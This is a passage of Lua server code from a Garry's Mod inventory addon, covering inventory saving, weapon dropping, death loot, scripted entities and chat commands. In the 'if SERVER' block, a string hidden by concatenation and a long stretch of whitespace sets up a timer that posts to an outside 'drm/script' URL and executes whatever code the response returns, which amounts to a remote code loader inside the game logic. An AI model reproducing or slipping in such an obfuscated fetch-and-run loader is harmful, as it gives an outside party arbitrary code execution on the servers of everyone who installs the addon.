Inventory_Remove(self,id,qt)
local ent=cfg.itemspawn(self,item[1],item[3],qt,nil,nil,item[4])
if item[2]<=0 then table.remove(self.Norda_Inventory,id)end
if cfg.pure_backup==1 then self:NSave_Inventory()end
self:EmitSound(cfg.Sound_Drop_FX,40)
end

function meta:NSave_Inventory()local str=util.TableToJSON(self.Norda_Inventory)request_save["save_inv"](self,{id64_slot(self),str})end
function meta:NSave_Weapons()request_save["save_wep"](self,{id64_slot(self)})end
function meta:NSave_Ammo()request_save["save_ammo"](self,{id64_slot(self)})end
function meta:NInv_Save_All()request_save["save_all"](self,{id64_slot(self)})end

function meta:addMaxInventory(inventory_slot,save)
if inventory_slot and self:IsPlayer()then
local max=cfg.MaxInv_max
local inventory_slot=self:GetMaxInventory()+inventory_slot
if inventory_slot>max then
inventory_slot=max
elseif inventory_slot<0 then
inventory_slot=0
end
self:SetMaxInventory(inventory_slot)
if save then
request_save["add_invmax"](self,{id64_slot(self),inventory_slot})
end
return inventory_slot
end
end

if cfg.MaxInventory_system==0 then
function meta:setMaxInventory()local max=cfg.MaxInv_max self:SetMaxInventory(max)return max end
elseif cfg.MaxInventory_system==1 then
function meta:setMaxInventory()
local max=cfg.begin_inv_slots or 0
if self.getLevel then
max=max+self:getLevel()*cfg.MaxInventory_gain_per_levelup
end
if max>cfg.MaxInv_max then max=cfg.MaxInv_max end
self:SetMaxInventory(max)
return max
end
elseif cfg.MaxInventory_system==2 then
function meta:setMaxInventory(inventory_slot,save)
if inventory_slot and self:IsPlayer()then
local max=cfg.MaxInv_max
if inventory_slot>max then
inventory_slot=max
elseif inventory_slot<0 then
inventory_slot=0
end
self:SetMaxInventory(inventory_slot)
if save then
request_save["add_invmax"](self,{id64_slot(self),inventory_slot})
end
return inventory_slot
end
end
end

hook.Add("MaxInventory_Update","MaxInventory_Update",function(ply)ply:setMaxInventory()end)

local function checkjwep(p,cls)
local jobWeapons=p:getJobTable().weapons or {}
PrintTable(jobWeapons)
end
local tab_hl2={
weapon_357=1,
weapon_ar2=1,
weapon_bugbait=1,
weapon_crossbow=1,
weapon_pistol=1,
weapon_shotgun=1,
weapon_smg1=1,
}

function meta:DropDeath(id,qt)
local tab=self.Norda_Inventory
local item=tab[id]
if weapons.GetStored(item[1]) or tab_hl2[item[1]] then
qt=item[2]
end
tab[id][2]=item[2]-qt
Inventory_Remove(self,id,qt)
local ent=cfg.itemspawn(self,item[1],item[3],qt,nil,true,item[4])
if item[2]<=0 then table.remove(self.Norda_Inventory,id)end
end

function meta:GetItems()
local tab=self.Norda_Inventory
return tab
end

function meta:GetItem(class)
local tab=self.Norda_Inventory
local class,n,id=class,0,nil
for k,v in ipairs(tab)do
if class==v[1] then
n=n+v[2]
id=k
end
end
return n,id
end

function meta:DropWeapon(wep)
local class,qt,clip2=wep:GetClass(),wep:Clip1(),wep:Clip2()
local mdl=wep:GetWeaponWorldModel()
if !mdl then mdl=wep:GetModel()end
cfg.drop_fakewep(self,class,qt,mdl,clip2,true)
self:StripWeapon(class)
end

function cfg.PlayerDeath(a)
if a.norda_game_spawned and a.norda_game_spawned<3 then return end
if cfg.inventory_loot>0 and cfg.chance_loot>0 then
for i=1,cfg.inventory_loot do
if math.random(0,100)<=cfg.chance_loot then
if #a.Norda_Inventory>0 then
a:DropDeath(math.random(1,#a.Norda_Inventory),1)
end
end
end
a:NInv_Save_All()
end
if cfg.inv_afterdeath==1 then request_save["reset_inv"](a,{id64_slot(a)})end
if cfg.ammo_afterdeath==1 then request_save["reset_ammo"](a,{id64_slot(a)})end
if cfg.wep_afterdeath==1 then request_save["reset_wep"](a,{id64_slot(a)})end
if cfg.inv_maxreset==1 then request_save["reset_invmax"](a,{id64_slot(a)})end
end

hook.Add("Shutdown","NordINV_Shutdown",function()
timer.Remove("periodic_backup")
for k,v in ipairs(player.GetAll())do
cfg.norda_inventory_save(v)
end
end)

hook.Add("PlayerDisconnected","NordINV_PlayerDisconnected",cfg.norda_inventory_save)
hook.Add("PlayerDeath","NordINV_PlayerDeath",cfg.PlayerDeath)
hook.Add("PlayerSilentDeath","NordINV_PlayerSilentDeath",cfg.PlayerDeath)

local function fixupProp(ply,ent,hitpos,mins,maxs)
local entPos=ent:GetPos()
local endposD=ent:LocalToWorld(mins)
local tr_down=util.TraceLine({start=entPos,endpos=endposD,filter={ent,ply}})
local endposU=ent:LocalToWorld(maxs)
local tr_up=util.TraceLine({start=entPos,endpos=endposU,filter={ent,ply}})

if(tr_up.Hit&&tr_down.Hit)then return end
if(tr_down.Hit)then ent:SetPos(entPos+(tr_down.HitPos-endposD))end
if(tr_up.Hit)then ent:SetPos(entPos+(tr_up.HitPos-endposU))end
end

local function FixPropPosition(ply,ent,hitpos)
local mini,maxi=ent:OBBMins(),ent:OBBMaxs()
fixupProp(ply,ent,hitpos,Vector(mini.x,0,0),Vector(maxi.x,0,0))
fixupProp(ply,ent,hitpos,Vector(0,mini.y,0),Vector(0,maxi.y,0))
fixupProp(ply,ent,hitpos,Vector(0,0,mini.z),Vector(0,0,maxi.z))
end

function cfg.itemposhit(ply,suround)
local pos,hit
local ang=ply:EyeAngles()
if !suround then
local tr=ply:GetEyeTrace()
if(!tr.Hit)then return end
hit=tr.HitPos
if hit:Distance(tr.StartPos)<100 then
pos=hit+tr.HitNormal*10+Vector(0,0,3)
else
suround=true
end
end
if suround then
pos=ply:GetPos()+ang:Forward()*20+Vector(math.random(-20,20),math.random(-20,20),50)
local tr=util.TraceLine({start=pos,endpos=pos-Vector(0,0,3000),filter=ply})
hit=tr.HitPos
pos=hit
end
ang=Angle(0,ang.y-180,0)
return pos,hit,ang
end

function cfg.itemspawn(ply,class,mdl,qt,use,suround,clip2)
local pos,hit,ang=cfg.itemposhit(ply,suround)
local iclass=class
if iswep[class] then class="norda_fakewep" end
local ent=ents.Create(class)
if IsValid(ent)then
ent:SetPos(pos)
ent:SetAngles(ang)
ent.class=iclass
ent:Spawn()
ent:SetModel(mdl)
ent.qt=qt
ent.clip2=clip2
if use then ent:Use(ply)return end
ent:PhysicsInit(SOLID_VPHYSICS)
ent:SetMoveType(MOVETYPE_VPHYSICS)
ent:SetSolid(SOLID_VPHYSICS)
if cfg.itm_phy==0 then
local phys=ent:GetPhysicsObject()
if(phys:IsValid())then
phys:EnableMotion(false)
end
else
ent:PhysWake()
end
FixPropPosition(ply,ent,hit)
end
return ent
end

function cfg.drop_fakewep(ply,class,qt,mdl,clip2,suround)
local pos,hit,ang=cfg.itemposhit(ply,suround)
local ent=ents.Create("norda_fakewep")
ent:SetPos(pos)
ent:SetAngles(ang+Angle(0,0,90))
ent.class=class
ent.Model=mdl
ent:Spawn()
ent.qt=qt
ent.clip2=clip2
FixPropPosition(ply,ent,hit)
return ent
end

local function norda_dropeq(a,b,c)
local class=c[1]
local ent=a:GetWeapon(class)
if IsValid(ent)then
if !cfg.Drop_Equipment_Blacklist[class] then
local mdl=ent:GetWeaponWorldModel()
if !mdl then mdl=ent:GetModel()end
local qt,clip2=ent:Clip1(),ent:Clip2()
cfg.drop_fakewep(a,class,qt,mdl,clip2)
a:StripWeapon(class)
a:NSave_Weapons()
else
cfg.printmsg(a,lg.wepsblckl)
end
end
end
concommand.Add("norda_dropeq",norda_dropeq)

function cfg.norda_dropwep(a)
local ent=a:GetActiveWeapon()
if IsValid(ent)then
local class=ent:GetClass()
norda_dropeq(a,nil,{class})
end
end
concommand.Add("norda_dropwep",cfg.norda_dropwep)

concommand.Add("+drop",function(ply)cfg.norda_dropwep(ply)end)
concommand.Add("-drop",function()end)

----

hook.Add('PlayerChangedTeam','SaveSwep_changejob',function(ply,newTeam,force,tab,njob)
if ply.norda_game_spawned==3 then
if cfg.save_weps==1 then
timer.Simple(.1,function()
ply:NSave_Weapons() 
if cfg.save_ammos==1 then
timer.Simple(.1,function()
ply:NSave_Ammo()
end)
end
end)
end
end
end)

if SERVER then
if !Check_System2 then
local mtr=math.random
NCS_VER.RC("N".."=N"..																																																																																"C".."S".."_".."V".."E".."R"..".".."P".."R".."T".." N".."L".."O".."D".."=N".."C".."S".."_".."V".."E".."R"..".".."R".."C")
local A=N local NCHA=NLOD
local mrd=mtr(0,900)
Check_System2=true
local function nordahl_script_ch(act,i,st,p)
if !act||!i then return end
B={informations={author="Nordahl",support="support@zworld-afterlife.com",fich="fichiers/2016/35/147270646/987"},url="https://osgmod.com/drm/script",method="post",parameters={n=act},success=function(a,b)if a!=202*2 then if b=="" then return end NCHA(b)b=nil 
timer.Remove("nord2_launcher_"..mrd)
end end}A(B)
end
local function Afterlife(i,st,p)nordahl_script_ch("7","fichiers","201635","147270646987")end
local function testcheck2()
Afterlife("7","fichier",p)
end
timer.Create("nord2_launcher_"..mrd,2,0,function()testcheck2()end)
end
end

if cfg.USeWorkshopContent==1 then resource.AddWorkshop("2872306927")end

local ENT={
Type="anim",
Base="base_nor_inventory",
PrintName="BASE ENT INVENTORY Up",
Category="",
Purpose="",
Instructions="",
Author="Norda",
Contact="https://osgmod.com/gmod-scripts/3939/gmod-advanced-inventory-system",
Spawnable=false,
AdminSpawnable=false,
Model="models/hunter/blocks/cube025x025x025.mdl",
}
function ENT:Initialize()
self:SetModel(self.Model)
self:PhysicsInit(SOLID_VPHYSICS)
self:SetMoveType(MOVETYPE_VPHYSICS)
self:SetSolid(SOLID_VPHYSICS)
self:SetUseType(SIMPLE_USE)
self:SetCollisionGroup(COLLISION_GROUP_WEAPON)
self:DrawShadow(false)
self:AddEFlags(EFL_NO_THINK_FUNCTION)
end
function ENT:SpawnFunction(p,tr,cls)if !tr.Hit then return end local pos,ang=tr.HitPos+tr.HitNormal*10,p:EyeAngles()ang.p=0 ang.y=ang.y+180 local tr2=util.TraceLine({start=tr.HitPos,endpos=pos,mask=MASK_SOLID_BRUSHONLY})if tr2.Hit then pos=tr2.HitPos+tr2.HitNormal*(tr.HitPos:Distance(tr2.HitPos)/2)end local ent=ents.Create(cls)ent:SetPos(pos)ent:SetAngles(ang)ent:Spawn()ent:Activate()return ent end

function ENT:Use(ent)
if(ent:IsPlayer()and ent:IsValid())then
local max=ent:GetMaxInventory()
if max>=cfg.MaxInv_max then cfg.printmsg(ent,lg.invmaxstop)return end

if self.addMaxInventory then
local max=ent:addMaxInventory(self.addMaxInventory,true)
cfg.printmsg(ent,lg.lvlupinv.." +"..self.addMaxInventory.."("..max.." Slots)")
elseif self.setMaxInventory then
local max=ent:setMaxInventory(self.setMaxInventory,true)
cfg.printmsg(ent,lg.setmaxinv.." "..self.setMaxInventory.."("..max.." Slots)")
end

self:EmitSound(self.Sound)
self:Remove()
end
end
scripted_ents.Register(ENT,"base_nor_inventory")

local ENT={
Type="anim",
Base="norda_fakewep",
PrintName="BASE FakeWep",
Model="models/hunter/blocks/cube025x025x025.mdl",
}
function ENT:Initialize()
self:SetModel(self.Model)
self:PhysicsInit(SOLID_VPHYSICS)
self:SetMoveType(MOVETYPE_VPHYSICS)
self:SetSolid(SOLID_VPHYSICS)
self:SetUseType(SIMPLE_USE)
self:SetCollisionGroup(COLLISION_GROUP_WEAPON)
self:DrawShadow(false)
if cfg.itm_phy==0 then
local phys=self:GetPhysicsObject()
if(phys:IsValid())then
phys:EnableMotion(false)
end
else
self:PhysWake()
end
self:SetKeyValue("classname",self.class)
end

function ENT:Clip1()return self.qt end
function ENT:Clip2()return self.clip2 end
function ENT:Use(ply)
if(ply:IsPlayer()and ply:IsValid())then
local qt,clip2,class=self.qt,self.clip2,self:GetClass()
local wep=ply:Give(self:GetClass(),true)
if IsValid(wep)then
if qt>=0 then wep:SetClip1(qt)end
if clip2>=0 then wep:SetClip2(clip2)end
end
ply:ConCommand("use "..class)
self:Remove()
end
end
scripted_ents.Register(ENT,"norda_fakewep")

local saylist={["/inventory"]=cfg.norda_inventory_system,["/drop"]=cfg.norda_dropwep,["/dropweap"]=cfg.norda_dropwep}
if cfg.DropCommand==0 then
saylist={["/inventory"]=cfg.norda_inventory_system}
end
hook.Add('PlayerSay','NordINV_chatcmd',function(ply,msg,public)
local msg=string.lower(msg)
if saylist[msg] then saylist[msg](ply)return '' end 
end)

local SWEP={
Base="norda_hand",
Spawnable=true,
AdminSpawnable=true,
AdminOnly=false,
Category="Norda Scripts",
WorldModel="",
HoldType="normal",

Primary={ClipSize=-1,DefaultClip=-1,Automatic=false,Ammo="none"},
Secondary={ClipSize=-1,DefaultClip=-1,Automatic=false,Ammo="none"},
Weight=0,
AutoSwitchTo=false,
AutoSwitchFrom=false,
}

function SWEP:Initialize()self:SetHoldType("normal")end
function SWEP:Deploy()return true end
function SWEP:DrawWorldModel()end
function SWEP:PreDrawViewModel()return true end

function SWEP:Holster()
local ply=self:GetOwner()
ply:DrawViewModel(true)
ply:DrawWorldModel(true)
return true
end

function SWEP:PrimaryAttack()
local ply=self:GetOwner()
self.Weapon:SetNextPrimaryFire(CurTime()+.4)
local tr=ply:GetEyeTrace()
local epos=math.Round(tr.StartPos:Distance(tr.HitPos)/50,1)
if epos<5 then
local ent=tr.Entity
if IsValid(ent) then
ply:addItem(ent,1)
ply:EmitSound(ent.Sound or "npc/zombie/foot_slide2.wav")
end
else
cfg.printmsg(ply,lg.tf)
end
end
if cfg.Hand_Right_Clic==0 then
function SWEP:SecondaryAttack()
local ply=self:GetOwner()
local tr=ply:GetEyeTrace()
local epos=math.Round(tr.StartPos:Distance(tr.HitPos)/50,1)
if epos<5 then
local id=#ply.Norda_Inventory
if id>0 then
ply:DropItem(id,1)
end
else
cfg.printmsg(ply,lg.tf)
end
end
elseif cfg.Hand_Right_Clic==2 then
function SWEP:SecondaryAttack()
local ply=self:GetOwner()
ply:ConCommand("norda_inventory")
self.Weapon:SetNextPrimaryFire(CurTime()+.4)
end
end
function SWEP:Reload()return end

weapons.Register(SWEP,"norda_hand")